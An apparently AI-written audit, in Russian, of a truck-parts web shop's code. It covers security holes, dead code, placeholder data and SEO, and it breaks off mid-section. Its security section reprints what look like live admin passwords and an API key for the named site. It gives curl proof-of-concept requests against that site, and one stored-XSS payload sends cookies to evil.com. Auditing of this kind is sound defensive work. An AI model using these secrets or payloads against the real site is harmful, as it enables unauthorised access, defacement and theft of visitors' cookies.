# АУДИТ ПРОЕКТА DAMAX (ooodamax.shop)

**Дата аудита:** 05 июня 2026  
**Аудитор:** OpenCode AI Agent (10 параллельных субагентов)  
**Объект:** `/home/bansheebbyy/Projects/drafts/Damax/`  
**Статус сайта:** Опубликован на `https://ooodamax.shop` (HTTP 302 — доступен)  
**Назначение:** Интернет-магазин автозапчастей для грузовых автомобилей (КАМАЗ)

---

## СВОДКА

Проект представляет собой монументальный франкенштейн из ~50 000 строк кода (JS/CSS/HTML), реализующий полноценный интернет-магазин с CMS, каталогом, корзиной, чекаутом, админ-панелью, Excel-импортом/экспортом, загрузкой фото и системой уведомлений. При этом проект содержит критические уязвимости безопасности, десятки килобайт мёртвого кода, фейковые данные на продакшен-сайте и практически нулевую SEO-оптимизацию.

**Вердикт:** Функциональный MVP, близкий к production по возможностям, но требующий немедленного аудита безопасности перед реальным использованием.

---

## 1. ОБЩАЯ АРХИТЕКТУРА

### 1.1. Стек технологий

| Компонент | Технология | Статус |
|-----------|------------|--------|
| Фронтенд | Vanilla JS (без фреймворков) | Активен |
| Стили | CSS3, inline-styles, `!important`-антипаттерны | Активен |
| Мобильная версия | Отдельный SPA (mobile.html + mobile.js) | Частично обрезан |
| Бэкенд | PHP 8.x (7 endpoints в `/api/`) | Активен |
| База данных | **Отсутствует**. JSON-файлы (`orders.json`, `site-data.json`) + `localStorage` | Критично |
| Облако | Firebase SDK загружен, но **не активен** | Мёртвый груз |
| | Supabase конфиг присутствует, но credentials пустые | Мёртвый груз |
| Excel | SheetJS (XLSX) через CDN | Активен |
| Анимации | AOS (Animate On Scroll), CSS keyframes | Активен |
| Иконки | Font Awesome 6 | Активен |
| Шрифты | Локальные `.woff2` (Cinzel, Lato, Montserrat, Dancing Script) | Активен |

### 1.2. Структура файлов

```
Projects/drafts/Damax/
├── index.html              # Редирект desktop/mobile по User-Agent
├── desktop.html            # ~5 919 строк — основной SPA
├── desktop.js              # ~8 188 строк — ядро десктопа
├── desktop-styles.css      # ~11 113 строк — стили десктопа
├── desktop-styles-fixed.css # Доп. фиксы
├── mobile.html             # ~1 678 строк — мобильный SPA
├── mobile.js               # ~3 914 строк — ядро мобильного
├── mobile-styles.css       # ~5 541 строк — стили мобильного
├── mobile-styles-fixed.css # Доп. фиксы
├── mobile-info-panel.css   # Стили info-панели
├── mobile-sync.js          # ~366 строк — синхронизация вкладок
├── admin-site.html         # ~3 014 строк — отдельная страница CMS
├── admin-site.js           # ~5 425 строк — логика CMS
├── admin-auth.js           # ~938 строк — скрытая авторизация
├── admin-utils.js          # ~366 строк — диагностика
├── admin-styles.css        # ~1 275 строк — **не используется**
├── checkout.js             # ~1 991 строк — оформление заказа (desktop)
├── checkout-styles.css     # ~51 578 строк — стили чекаута
├── cart.html               # Страница корзины (mobile)
├── catalog.js              # ~1 497 строк — панель каталога
├── product-search.js       # ~362 строк — **мёртвый** поиск
├── search-products.js      # ~445 строк — активный поиск
├── search-animation.js     # ~198 строк — анимации поиска
├── products-api.js         # ~931 строк — API товаров
├── notification.js         # ~877 строк — система уведомлений
├── notifications.css       # ~24 016 строк — стили уведомлений
├── settings.js             # ~1 516 строк — настройки сайта
├── settings-styles.css     # ~22 437 строк — стили настроек
├── local-data.js           # ~448 строк — загрузка/кэширование
├── api-client.js           # ~203 строк — offline-first fetch
├── script-coordinator.js   # ~127 строк — координатор событий
├── console-brand.js        # ~111 строк — анти-дебаг консоли
├── config.js               # ~196 строк — базовая конфигурация
├── firebase-config.js      # ~39 строк — пустой Supabase-конфиг
├── proxy-server.js         # ~46 строк — Node.js прокси (не используется)
├── package.json            # Зависимости npm (не используются)
├── package-lock.json       # Рассинхронизирован с package.json
├── .htaccess               # mod_rewrite, редиректы
├── save-data.php           # ~59 строк — **критично уязвим**
├── api/
│   ├── admin-auth.php      # ~100 строк — авторизация админа
│   ├── get-orders.php      # ~78 строк — чтение заказов
│   ├── orders.php          # ~75 строк — создание заказа
│   ├── update-order.php    # ~70 строк — обновление заказа
│   ├── publish.php         # ~89 строк — публикация каталога
│   ├── upload-photo.php    # ~236 строк — загрузка фото
│   └── list-photos.php     # ~65 строк — листинг фото
├── about.html              # Страница "О компании"
├── advantages.html         # Преимущества
├── delivery-payment.html   # Доставка и оплата
├── privacy-policy.html     # Политика конфиденциальности
├── privacy-consent.html    # Согласие на обработку ПДн (орфан)
├── terms-of-use.html       # Условия пользования (орфан)
├── warranty-return.html    # Гарантия и возврат
├── account.html            # Личный кабинет
├── users.html              # Пользователи (**с бэкдором на Ё**)
├── counterparty-form.css   # Стили карточки контрагента
├── counterparty-styles.css # Доп. стили контрагента
├── decorative-styles.css   # Декоративные стили (часть мёртва)
├── info-panel-styles.css   # Стили info-панели
├── fonts/                  # 12 файлов .woff2 (локальные шрифты)
├── images/                 # Почти пустая директория
├── sounds/                 # Пустая директория
├── .vscode/                # Конфиг IDE (не часть сайта)
├── .git/                   # Git-репозиторий
├── README.md               # ~65 963 строки — документация (**с паролями!**)
├── PHOTO_UPLOAD_INSTRUCTIONS.md
├── PHOTO_UPLOAD_FIX.md
└── PHOTO_SERVER_SUMMARY.md
```

### 1.3. Поток данных

```
Клиент (localStorage)
    ↑↓
PHP API (/api/*.php) ←→ JSON-файлы (orders.json, site-data.json)
    ↑
Админ-панель (admin-site.html) ←→ Excel/XLSX импорт-экспорт
```

**Ключевое ограничение:** нет реляционной базы данных. Все данные живут в плоских JSON-файлах на сервере и в `localStorage` браузера. Это упрощает хостинг, но создаёт race conditions и ограничивает масштабируемость.

---

## 2. ФУНКЦИОНАЛЬНЫЕ МОДУЛИ

### 2.1. Каталог товаров (`catalog.js` + `desktop.js` + `mobile.js`)

**Реализовано:**
- 5 демо-категорий (Электроника, Игрушки, Одежда, Аксессуары, Бытовая техника) — **не соответствуют автозапчастям**
- 9 демо-подкатегорий (Телефоны, Ноутбуки, Планшеты, Плюшевые игрушки, Конструкторы, Футболки, Джинсы, Часы, Сумки)
- Живая фильтрация по категориям/подкатегориям
- Горизонтальная карусель категорий (desktop) / вкладки (mobile)
- Иконки Font Awesome (частично отключены)

**Хранение:**
- Приоритет 1: `localStorage` (`categories`, `subcategories`, `products`)
- Приоритет 2: Firestore (если настроен `window.firebaseDB`) — **не работает**
- Fallback: демо-данные, зашитые в `catalog.js`

**Проблемы:**
- Выбор категории вызывает `window.location.reload()` вместо динамической фильтрации
- Категории "Электроника/Игрушки/Одежда" — явно не для магазина автозапчастей
- Нет серверного API для категорий — только `localStorage`

### 2.2. Корзина и оформление заказа

**Desktop (`checkout.js`):**
- Требует авторизации (`isUserLoggedIn()` проверяет `localStorage.userData`)
- Модальное окно с выбором способа связи (Телефон / WhatsApp / Telegram / Email)
- Комментарий до 500 символов
- Итоговая сумма (доставка "Согласовывается")
- Генерация номера заказа: `ORD-YYMMDD-NNNNN` (random 5 цифр)
- Сохранение в `localStorage` (`adminOrders`, `orders`, `orderHistory`, `registeredUsers[].orders`)
- Отправка на сервер: `POST /api/orders.php`

**Mobile (`cart.html` + `mobile.js`):**
- **Не требует авторизации** — гостевое оформление
- Пошаговый чекаут (шаги 1-3) с прогресс-баром
- Поля: имя, фамилия, email, телефон, адрес/самовывоз, способ оплаты
- Доставка: pickup = 0 ₽, courier/post = 300 ₽ (хардкод)

**Сервер (`api/orders.php`):**
- Принимает любой JSON без авторизации
- Генерирует номер заказа, если не указан
- Уменьшает остатки товаров в `site-data.json`
- Сохраняет в `orders.json`
- **Нет проверки достаточности остатков перед списанием** — можно заказать больше, чем есть

**Проблемы:**
- Разные endpoint'ы: desktop → `/api/orders.php`, mobile (cart.html) → `/api/orders`
- Коллизии номеров заказов (random, не sequential)
- Отсутствие транзакционности (`flock`) — race condition при одновременных заказах
- Отсутствие интеграции платёжных систем — radio-кнопки "Банковская карта/Наличные/Онлайн" без функционала
- Нет email/Telegram-уведомлений админу о новых заказах

### 2.3. Админ-панель (CMS)

**9 вкладок:**
1. **Товары** — CRUD, поиск, массовое удаление, модальное окно карточки
2. **Категории** — управление категориями и подкатегориями
3. **Документы** — реквизиты, доставка, оплата, гарантии
4. **Политика конфиденциальности** — редактор секций с drag-and-drop
5. **Доставка и оплата** — редактор страницы, способы доставки/оплаты
6. **О компании** — редактор about, реквизиты компании
7. **Преимущества** — карточки преимуществ с иконками FontAwesome
8. **Информационная панель** — контакты, доставка, график работы, выбор иконок
9. **Настройки** — название сайта, футер, геолокация (Google Maps), прайс-лист, соцсети, Telegram-бот

**Загрузка фото — 3 режима:**
1. URL ссылки — просто сохраняется строка
2. На сервер — `POST api/upload-photo.php`, имитация прогресса таймером (fake progress bar)
3. Встроить (base64) — FileReader, ограничение 5MB, предупреждение о переполнении `localStorage`

**Excel импорт/экспорт (SheetJS):**
- 4 шаблона: полный формат, расширенные заголовки, упрощённый формат, инструкция
- Автоопределение формата (Named / Indexed)
- Парсинг цен: `10,000₽`, `10 000`, `10.50`
- Автосоздание категорий/подкатегорий при импорте
- Транслитерация названий в код (`generateCode()`)

**Авторизация:**
- Скрытая активация: ввод слова `admin` в поле поиска
- Два уровня: L1 (`detali.kamaz.99`) / L2 (`bansheebbyy.46`)
- Сессия в `sessionStorage` (`adminSession`)
- Rate limiting: 3 неудачные попытки → блокировка 30 секунд
- Panic Button: тройной Escape → скрытие админ-UI
- Логирование: браузер, ОС, разрешение, действия в `localStorage`

### 2.4. Поиск

**Две системы (дублирование):**

1. **`product-search.js`** (мёртвый) — поиск по DOM-элементам `.product-card`, префиксы: `название:`, `артикул:`, `категория:`, `описание:`
2. **`search-products.js`** (активный) — поиск по всей базе в `localStorage`, рендеринг результатов в отдельный контейнер

**`search-animation.js`** — анимации поля поиска, focus/blur, кнопки фильтров

### 2.5. Система уведомлений (`notification.js` + `notifications.css`)

- Типы: `info`, `success`, `error`, `warning`, `custom`
- Позиции: 6 вариантов (углы + центры)
- Анимации: bounce, fade, slide, shake, pulse, flip, zoom, glitch
- Темы: light, dark, glass, neon, gradient, minimal
- Прогресс-бар с паузой при `mouseenter`
- Конфетти при `success` (20 частиц)
- Звук через `window.settingsModule.playSound()`
- Клик по уведомлению открывает разные модалки

**Мобильная версия:** `showNotification` — пустая заглушка (*"уведомления не показываются на мобильной версии"*)

### 2.6. Настройки сайта (`settings.js` + `settings-styles.css`)

- Темы оформления: default, dark, contrast, elegant, nature, neon, pastel, vintage, tech
- Акцентный цвет: 10 предустановленных
- Анимации: on/off, full/low resource
- Размер шрифта: small/normal/large
- Звук: on/off, volume 0-100
- Уведомления: on/off, duration 3000/5000/7000/10000ms
- Кэш: small/medium/large
- Приватность: analytics, auto-clean session
- API: on/off, debug mode

**Серверная гидратация:**
- `loadAndApplySettings()` ходит на `/api/settings`
- Применяет: `site_favicon`, `site_name`, `contact_phone`, `contact_email`, `address`, `working_hours`, соцсети
- `lockBrandingToStaticText()` — `MutationObserver` блокирует изменение брендинга

### 2.7. Синхронизация (`mobile-sync.js`)

**3 канала:**
1. `localStorage` events — префикс `mobile_`
2. `postMessage` — немедленная доставка в другие окна/iframe
3. Серверный flush — debounce 800ms → `POST /api/publish.php`

**Подмена методов админки:**
- `window.siteAdmin.saveProducts`, `.saveCategories`, `.saveSubcategories` переопределяются для автоматической публикации

### 2.8. Offline-first (`api-client.js`)

Патч глобального `window.fetch`:
- Если `USE_LOCAL_DATA = true` — GET-запросы к `/api/*` обслуживаются из `localStorage` без сервера
- Эмулируются: `site-status`, `categories`, `subcategories`, `products`
- Если флаг не установлен — маршрутизация по списку `ORIGINS` с fallback

**Конфликт:** `mobile.js` тоже патчит `window.fetch` — перезаписывает `api-client.js`

---

## 3. БЭКЕНД (PHP API)

### 3.1. Эндпоинты

| Endpoint | Метод | Авторизация | Что делает | Уязвимости |
|----------|-------|-------------|------------|------------|
| `admin-auth.php` | POST | Нет (это логин) | Проверка пароля L1/L2, rate limit 3 попыток | Секреты в `admin-credentials.php` или ENV; нет CAPTCHA; нет `session_regenerate_id` |
| `get-orders.php` | GET | `X-Admin-Key: chern2-admin-2026` | Чтение заказов, фильтрация, поиск | Секрет захардкожен; нет rate limit; читает весь файл в память |
| `orders.php` | POST | **Нет** | Создание заказа, генерация номера, списание остатков | **Нет авторизации**; race condition; нет валидации входных данных; можно подделать `status` |
| `update-order.php` | POST | `X-Admin-Key` | Обновление `status` и `admin_notes` | Секрет захардкожен; нет валидации `status`; race condition |
| `publish.php` | POST | PHP session (`admin_level >= 1`) | Публикация каталога в `site-data.json` | Race condition; `updated_by` всегда `'admin'` (баг с `adminName`); session fixation |
| `upload-photo.php` | POST | **Нет** | Загрузка файла в `/photos/`, thumbnail GD | **Нет авторизации**; DoS по диску; потенциальный обход MIME; undefined `$imageInfo` |
| `list-photos.php` | GET | **Нет** | Список загруженных фото с метаданными | **Нет авторизации**; раскрытие абсолютного пути сервера |
| `save-data.php` | POST | **Нет** | Перезапись `site-data.json` любым JSON | **Полное отсутствие авторизации** = контроль над всем каталогом; race condition; DoS по размеру |

### 3.2. Общие проблемы PHP

1. **Нет `flock()`** — race conditions при записи JSON-файлов
2. **CORS `Access-Control-Allow-Origin: *`** на всех endpoints
3. **Отсутствие CSRF-токенов** на state-changing операциях
4. **Отсутствие логирования** — невозможно расследовать инциденты
5. **Отсутствие `robots.txt` / `.htaccess` защиты** — `README.md`, `site-data.json`, `orders.json` доступны публично
6. **302 редиректы вместо 301** — вес страниц не передаётся SEO

---

## 4. БЕЗОПАСНОСТЬ — КРИТИЧЕСКИЕ УЯЗВИМОСТИ

### 4.1. Захардкоженные секреты

**Файл:** `admin-auth.js:10-11`
```javascript
const PASS_L1 = 'detali.kamaz.99';
const PASS_L2 = 'bansheebbyy.46';
```

**Файл:** `desktop.js:7340`
```javascript
const ORDERS_ADMIN_KEY = 'chern2-admin-2026';
```

**Файлы:** `api/get-orders.php:13`, `api/update-order.php:18`
```php
define('ADMIN_SECRET', 'chern2-admin-2026');
```

**Файл:** `README.md:1095-1097`
```
PASS_L1  = 'detali.kamaz.99'
PASS_L2  = 'bansheebbyy.46'
```

**Последствия:**
- Любой посетитель открывает DevTools → Sources → находит пароли → вводит `admin` в поиск → получает полный доступ к CMS
- `curl -H "X-Admin-Key: chern2-admin-2026" https://ooodamax.shop/api/get-orders.php` — чтение всех заказов
- `curl https://ooodamax.shop/README.md` — получение всех учётных данных

### 4.2. Отсутствие авторизации на критических endpoints

**`save-data.php`** — любой анонимный POST перезаписывает `site-data.json`:
```bash
curl -X POST -H "Content-Type: application/json" \
     -d '{"products":[{"id":1,"name":"HACKED","price":0}]}' \
     https://ooodamax.shop/save-data.php
```

**`upload-photo.php`** — любой может заливать файлы (DoS по диску):
```bash
curl -X POST -F "photo=@image.jpg" https://ooodamax.shop/api/upload-photo.php
```

**`orders.php`** — любой может создавать заказы и списывать остатки:
```bash
curl -X POST -H "Content-Type: application/json" \
     -d '{"items":[{"product_id":"1","quantity":999}]}' \
     https://ooodamax.shop/api/orders.php
```

### 4.3. Stored XSS

Множественные `innerHTML` с пользовательскими данными без экранизации:

- `desktop.html:1878-1892` — контакты/доставка/график (`innerHTML = html`)
- `settings.js:1179,1204,1229,1254` — футер (`innerHTML`)
- `admin-site.js:775` — список товаров (`container.innerHTML = products.map(...)`)
- `checkout.js:1127` — модальное окно успеха (`innerHTML` с `${order.orderNumber}`)
- `users.html:655-691` — таблица пользователей (`innerHTML = tableHTML`)

**POC:**
```bash
curl -X POST -H "Content-Type: application/json" \
     -d '{"infoPanelData":{"contacts":{"phone_label":"<img src=x onerror=fetch(\'https://evil.com/?c=\'+document.cookie)">}}}' \
     https://ooodamax.shop/save-data.php
```

### 4.4. postMessage без проверки origin

```javascript
// admin-site.js:704,3964,4309
window.parent.postMessage({ type: 'updateSettings', settings: updatedSettings }, '*');

// mobile-sync.js:110
window.postMessage({ type: 'mobile_sync', syncType: type, data: syncData }, '*');
```

Любой iframe или `window.opener` может подделать сообщение и перезаписать `localStorage`.

### 4.5. Бэкдор на клавише `Ё` (`users.html`)

```javascript
// users.html:516-527
if (e.keyCode === 192) { toggleAdminPanel(); }
```

Панель позволяет удалить всех пользователей (`confirm()`), экспортировать данные, очистить `localStorage`.

### 4.6. Анти-отладочный код (`desktop.js`)

```javascript
// desktop.js:3506-3579
eval(...); // динамическое создание функции из строки
// Переопределение EventTarget.prototype.removeEventListener
// Самовосстанавливающийся MutationObserver
```

Мешает аудиту, затрудняет отладку, использует `eval` с потенциально небезопасными строками.

---

## 5. МЁРТВЫЙ КОД И МУСОР

### 5.1. Неиспользуемые CSS-файлы

| Файл | Строк | Почему мёртв | Объём мусора |
|------|-------|--------------|--------------|
| `admin-styles.css` | ~1 275 | Bootstrap-подобные классы, не используются в `admin-site.html` | ~12-15 KB |

### 5.2. Мёртвые CSS-блоки (используемые файлы)

| Файл | Класс/блок | Строки | Почему мёртв | Объём |
|------|-----------|--------|--------------|-------|
| `desktop-styles.css` | `.modal-auth`, `.modal-register`, etc. | 2508-4723 | Полноценный auth-modal (~2200 строк CSS), которого нет в DOM | ~45,9 KB |
| `desktop-styles.css` | `.top-cloud` | 79-120 | Скрыт `display: none !important`, ниже 40+ строк адаптива | ~0,8 KB |
| `desktop-styles.css` | `.settings-menu`, `.settings-tab`, etc. | ~3941-4514 | Старые классы настроек, JS генерирует другую разметку | ~4,0 KB |
| `decorative-styles.css` | `.contact-island` | 107-467 | `display: none !important`, ~360 строк hover/анимаций | ~8,6 KB |
| `checkout-styles.css` | `.delivery-options-tabs`, `.address-map-section`, etc. | ~839-1800 | Старые формы доставки/оплаты, не используются | ~21,3 KB |
| `mobile-styles.css` | Разрозненные классы | — | ~3-4 KB неиспользуемых | ~3,5 KB |
| `settings-styles.css` | `.modal-settings__save`, `.ripple-effect` | ~252, 347 | Не добавляются динамически | ~0,5 KB |
| `notifications.css` | `.notification-message` (1 дефис), `.notification-enter`/`.notification-exit` | 177, 435-438 | Несоответствие BEM (`__` vs `-`) | ~0,3 KB |

**Итого мёртвого CSS:** ~**110 KB** из ~25182 строк (~15-17%)

### 5.3. Закомментированные блоки

| Файл | Строки | Что закомментировано | Объём |
|------|--------|----------------------|-------|
| `desktop.js` | 1409-1428 | `loginButton.addEventListener` | 20 строк |
| `desktop.js` | 1434-1445 | Обработчик закрытия логин-модалки | 12 строк |
| `desktop.js` | 1449-1462 | `window.addEventListener('click', ...)` для модалки | 14 строк |
| `desktop.js` | 1520-1533 | Переключение видимости форм | 14 строк |
| `desktop.js` | 1745-1764 | `forgotPasswordForm` | 20 строк |
| `desktop.js` | 1858-1924 | `showLoginModal` функция | 67 строк |
| `mobile.js` | 3656-3687 | `isAdmin()` и управление `floatingAdmin` | 32 строки |

### 5.4. Демо-данные и тестовый код

| Файл | Строки | Что | Примечание |
|------|--------|-----|------------|
| `desktop.js` | 5757-5776 | `DEMO_PRODUCTS_SUBCATS` | Электроника, игрушки, одежда |
| `desktop.js` | 4896-4938 | `testOrder` | Фейковые товары, адрес "г. Москва, ул. Тестовая" |
| `mobile.js` | 3765-3785 | `testProducts` | SKU `TEST001`, `TEST002` |
| `mobile.js` | 3796-3810 | `testSettings` | Placeholder-контакты |
| `admin-site.js` | 2882-2894 | Шаблон XLSX с `Пример товара` | |
| `admin-site.js` | 4015 | `window.testFooterUpdate` | Тестовая утилита |
| `admin-site.js` | 4529-4587 | `testTelegramConnection()` | Тестовая функция |
| `settings.js` | 1389 | `window.testSettings` | Тестовая утилита |

### 5.5. Орфан-страницы (нет ссылок)

- `privacy-consent.html` — согласие на обработку ПДн
- `terms-of-use.html` — условия пользования
- `account.html` — личный кабинет (ссылки есть, но UI отключён)

### 5.6. Мёртвые JS-модули

| Файл | Строки | Почему мёртв | Замена |
|------|--------|--------------|--------|
| `product-search.js` | ~362 | Вытеснен `search-products.js` | `search-products.js` |
| `firebase-config.js` | ~39 | Supabase не подключён, конфиг пустой | — |
| `proxy-server.js` | ~46 | Не используется, проксирует сам на себя | — |
| `console-brand.js` | ~111 | Декоративный, только очищает консоль | — |
| `script-coordinator.js` | ~127 | Вызывается только вручную | — |
| `admin-utils.js` | ~366 | Только консольные утилиты | — |

### 5.7. Прочий мусор

- `package.json` + `package-lock.json` — npm не используется для клиентской части
- `.vscode/settings.json` — конфиг IDE с портом LiveServer 5501
- `README.md` + 3 `PHOTO_UPLOAD_*.md` — dev-документация в web-root
- `.git/` — Git-репозиторий в web-root

---

## 6. РЕАЛЬНЫЕ VS ФЕЙКОВЫЕ ДАННЫЕ

### 6.1. Реальные данные бизнеса (ДАМАКС)

| Данные | Значение | Где найдено | На сайте |
|--------|----------|-------------|----------|
| Телефон | 8-917-244-10-83 | `desktop.html:1036` | ✅ |
| Telegram | 8-960-070-66-66 | `desktop.html:1037` | ✅ |
| Email | info@damax.ru | `desktop.html:1038` | ✅ |
| Название | ДАМАКС, автозапчасти для грузовых | `desktop.html:989` | ✅ |
| Режим работы | Пн-Пт: 9:00 — 18:00 | `desktop.html:1066` | ✅ |
| Выходные | Сб-Вс: выходной | `desktop.html:1067` | ✅ |
| Доставка по городу | от 500 руб. | `desktop.html:1051` | ✅ |
| Доставка по России | транспортными компаниями | `desktop.html:1052` | ✅ |
| Самовывоз | бесплатно | `desktop.html:1053` | ✅ |
| Юридический адрес | 423816, Республика Татарстан, Г.О. Город Набережные Челны, Пр-кт Им Вахитова, Д. 44/78, КВ.16 | `privacy-policy.html:311` | ✅ |

### 6.2. Placeholder-данные, торчащие на продакшене

| Данные | Значение | Где найдено | На сайте |
|--------|----------|-------------|----------|
| Телефон | +7 (999) 123-45-67 | `desktop.html:1557` (скрытый блок) | ⚠️ В DOM |
| Email | info@example.com | `desktop.html:1558` (скрытый блок) | ⚠️ В DOM |
| Адрес | ул. Примерная, 123 | `desktop.html:1559` (скрытый блок) | ⚠️ В DOM |
| Адрес | г. Москва, ул. Примерная, 123 | `desktop.html:1068` (график работы) | ✅ Виден |
| Название | НАЗКОМП | `terms-of-use.html:192` | ✅ Виден |
| ИНН | ИНН!!!ы | `terms-of-use.html:192` | ✅ Виден |
| ОГРН | ОГРН | `terms-of-use.html:192` | ✅ Виден |
| Юр. адрес | ЮРАДР | `terms-of-use.html:192` | ✅ Виден |
| Почтовый адрес | ПОЧТАДР | `terms-of-use.html:~390` | ✅ Виден |
| Email | ЭМАЙЛКОМП | `terms-of-use.html:~390` | ✅ Виден |
| Телефон | !!! | `terms-of-use.html:~390` | ✅ Виден |
| ИНН | ИНН | `privacy-consent.html:178` | ✅ Виден |
| ОГРН | ОГРН | `privacy-consent.html:178` | ✅ Виден |
| Юр. адрес | ЮРАДР | `privacy-consent.html:178` | ✅ Виден |
| Почтовый адрес | 123456, г. Москва, ул. Примерная, д. 123 | `privacy-consent.html:258` | ✅ Виден |
| ИНН | 7700000000 | `desktop.html:1711` (карточка контрагента) | ⚠️ В форме |
| КПП | 770000000 | `desktop.html:1720` | ⚠️ В форме |
| ОГРН | 1000000000000 | `desktop.html:1730` | ⚠️ В форме |
| Телефон | +7 (999) 123-45-67 | `desktop.html:1757` | ⚠️ В форме |

### 6.3. Демо-категории (не соответствуют автозапчастям)

- Электроника, Игрушки, Одежда, Аксессуары, Бытовая техника
- Телефоны, Ноутбуки, Планшеты, Плюшевые игрушки, Конструкторы, Футболки, Джинсы, Часы, Сумки

---

## 7. МОБИЛЬНАЯ ВЕРСИЯ

### 7.1. Чем отличается от desktop

| Функция | Desktop | Mobile | Примечание |
|---------|---------|--------|------------|
| Ширина | Responsive | Фиксированная `max-width: 480px` | |
| Viewport | Стандартный | `user-scalable=no` | Плохо для accessibility |
| Категории | Горизонтальная карусель | Вкладки "Популярные/Со скидкой" | |
| Футер | 4 кнопки (звонок, написать, запрос на расчёт, прайс) | 2 кнопки (звонок, написать) | |
| Уведомления | Полноценные (`notification.js`) | Отключены (пустые заглушки) | |
| Авторизация | Требуется для чекаута | Не требуется (гостевой) | |
| Корзина на главной | Иконка + счётчик | **Нет видимой корзины** | Пользователь не видит добавленные товары |
| Карусель категорий | Работает | Отключена (*"Категории не используются в мобильной версии"*) | |
| Проверка статуса сайта | Работает | Отключена ("офлайн-режим") | |
| `settings.js` | Подключён | Закомментирован | |

### 7.2. Критические баги mobile

1. **Регистрация сломана** — `submit` повешен на `<button>` вместо `<form>`, событие не срабатывает
2. **Корзина невидима** — нет элемента `.cart-wrapper` / `.cart-count` в DOM, счётчик не работает
3. **Разные endpoint'ы заказов** — `cart.html` → `/api/orders`, inline-форма → `/api/orders.php`
4. **Фейковая загрузка файлов** — в форме есть `<input type="file">`, но отправляются только метаданные (`name`, `size`, `type`), не сами файлы
5. **Memory leak** — `MutationObserver` на поиске никогда не отключается (`observer.disconnect()` отсутствует)
6. **Несостыковка URL** — `mobile.html:692` и `desktop.html:4515` редиректят на несуществующий `catalog-editor.html`
7. **Кнопка админа всегда видна** — `floatingAdmin` показывается через 2 секунды без проверки авторизации

### 7.3. Объём кода mobile

| Файл | Строки |
|------|---------|
| `mobile.html` | ~1 678 |
| `mobile.js` | ~3 914 |
| `mobile-styles.css` | ~5 541 |
| `mobile-styles-fixed.css` | ~3 721 |
| `mobile-info-panel.css` | ~10 783 |
| `mobile-sync.js` | ~366 |
| **Итого** | **~26 003** |

---

## 8. SEO-АУДИТ (20/100 баллов)

### 8.1. Что отсутствует на ВСЕХ страницах

| Элемент | Статус | Влияние |
|---------|--------|---------|
| `sitemap.xml` | ❌ Отсутствует | Поисковики не видят структуру |
| `robots.txt` | ❌ Отсутствует | Нельзя управлять индексацией |
| `meta description` | ❌ На всех страницах | Нет сниппетов в выдаче |
| `meta keywords` | ❌ На всех страницах | Устарело, но отсутствует |
| Open Graph (`og:*`) | ❌ На всех страницах | Нет превью в соцсетях |
| `link rel="canonical"` | ❌ На всех страницах | Дубли индексируются отдельно |
| `meta robots` | ❌ На всех страницах | Нет управления индексацией |
| Schema.org / JSON-LD | ❌ На всех страницах | Нет rich snippets |

### 8.2. Проблемы по страницам

| Страница | Title | H1 | Внутренние ссылки | Примечание |
|----------|-------|----|-------------------|------------|
| `index.html` | "Damax" | Нет | ✅ На /desktop, /mobile | Нет ключевых слов |
| `desktop.html` | "Дамакс" | **Нет!** | ⚠️ Слабые | Placeholder-контакты в DOM |
| `mobile.html` | "Damax — Мобильная версия" | **Нет!** | ⚠️ Слабые | `user-scalable=no` |
| `about.html` | "О компании - «ДАМАКС»" | "О компании" | ⚠️ Только на index | Нет ключевых слов |
| `cart.html` | "Корзина — Damax" | **Нет** (H2) | ✅ account, index | Нет ключевых слов |
| `privacy-policy.html` | "Политика... — Damax" | "Политика..." | ⚠️ Только index | |
| `terms-of-use.html` | "Условия... — Damax" | "Условия..." | ⚠️ Только index | **Фейковые данные видны** |
| `warranty-return.html` | "Гарантия... — Damax" | "Гарантии..." | ⚠️ Только index | **Фейковые данные видны** |

### 8.3. Технические проблемы

1. **Дублирование контента** — `desktop.html` и `mobile.html` — два файла с одинаковым контентом, нет `canonical` между ними
2. **302 редиректы** в `.htaccess` вместо 301 — вес не передаётся
3. **Нет редиректа** HTTP → HTTPS, www/non-www
4. **30+ HTTP-запросов** на страницу (CSS, JS, шрифты, CDN)
5. **Нет минификации** — файлы с понятными именами, не `.min.js`
6. **Firebase SDK загружается** на статических страницах (privacy-policy, terms-of-use) — лишний запрос
7. **Alt-теги** — "Фото 1", "Фото 2", "Изображение товара" — бесполезны для SEO

### 8.4. Рекомендации по SEO

**Критично:**
1. Добавить `meta description` и `title` с ключами на все страницы
2. Добавить `H1` на desktop.html и mobile.html
3. Создать `sitemap.xml` + `robots.txt`
4. Добавить `link rel="canonical"` на все страницы
5. Решить проблему дубля desktop/mobile (canonical или адаптивный дизайн)

**Важно:**
6. Open Graph теги для соцсетей
7. Schema.org JSON-LD (Organization, LocalBusiness, Product)
8. Хлебные крошки (BreadcrumbList)
9. Улучшить внутреннюю перелинковку

**Желательно:**
10. Объединить CSS/JS файлы
11. Добавить `defer`/`async`
12. Минифицировать ресурсы
13. Убрать `maximum-scale=1.0` из mobile viewport

---

## 9. ПРОИЗВОДИТЕЛЬНОСТЬ И ОПТИМИЗАЦИЯ

### 9.1. Размеры файлов

| Файл | Строки | Размер (оценка) | Примечание |
|------|--------|-----------------|------------|
| `desktop.js` | 8 188 | ~317 KB | Огромный, блокирует рендеринг |
| `desktop-styles.css` | 11 113 | ~230 KB | |
| `mobile.js` | 3 914 | ~173 KB | |
| `mobile-styles.css` | 5 541 | ~114 KB | |
| `admin-site.js` | 5 425 | ~262 KB | |
| `checkout-styles.css` | — | ~51 KB | |
| `notifications.css` | — | ~24 KB | |
| `settings-styles.css` | — | ~22 KB | |
| **Всего CSS** | ~25 182 | ~470 KB | |
| **Всего JS** | ~30 000+ | ~1.1 MB | |
| **Мёртвый CSS** | ~3 500-4 000 | ~110 KB | ~17% всего CSS |

### 9.2. Количество HTTP-запросов

- 13 CSS-файлов проекта
- 21 JS-файл проекта
- 12 шрифтов `.woff2`
- 5+ внешних CDN (Font Awesome, AOS, SheetJS, Parse SDK, Firebase SDK)
- **Итого: 30+ запросов на страницу**

### 9.3. Антипаттерны производительности

- `!important` — **135+ использований** в CSS (костыли вместо нормального каскада)
- Нет `defer`/`async` у многих inline-скриптов
- `desktop.js` — монолитный файл 8K+ строк без разбиения на модули
- `eval()` в `desktop.js` — динамическое создание функций из строк
- Firebase/Supabase SDK загружаются, но не используются — мёртвый вес

---

## 10. КОНФЛИКТЫ И ДУБЛИРОВАНИЕ

### 10.1. JavaScript

1. **Двойной патч `window.fetch`** — `api-client.js` и `mobile.js` перезаписывают друг друга
2. **Тройное `window.addToCart`** — `desktop.js`, `mobile.js`, `products-api.js` создают/перезаписывают
3. **Двойной `window.showNotification`** — `desktop.js` и `notification.js`
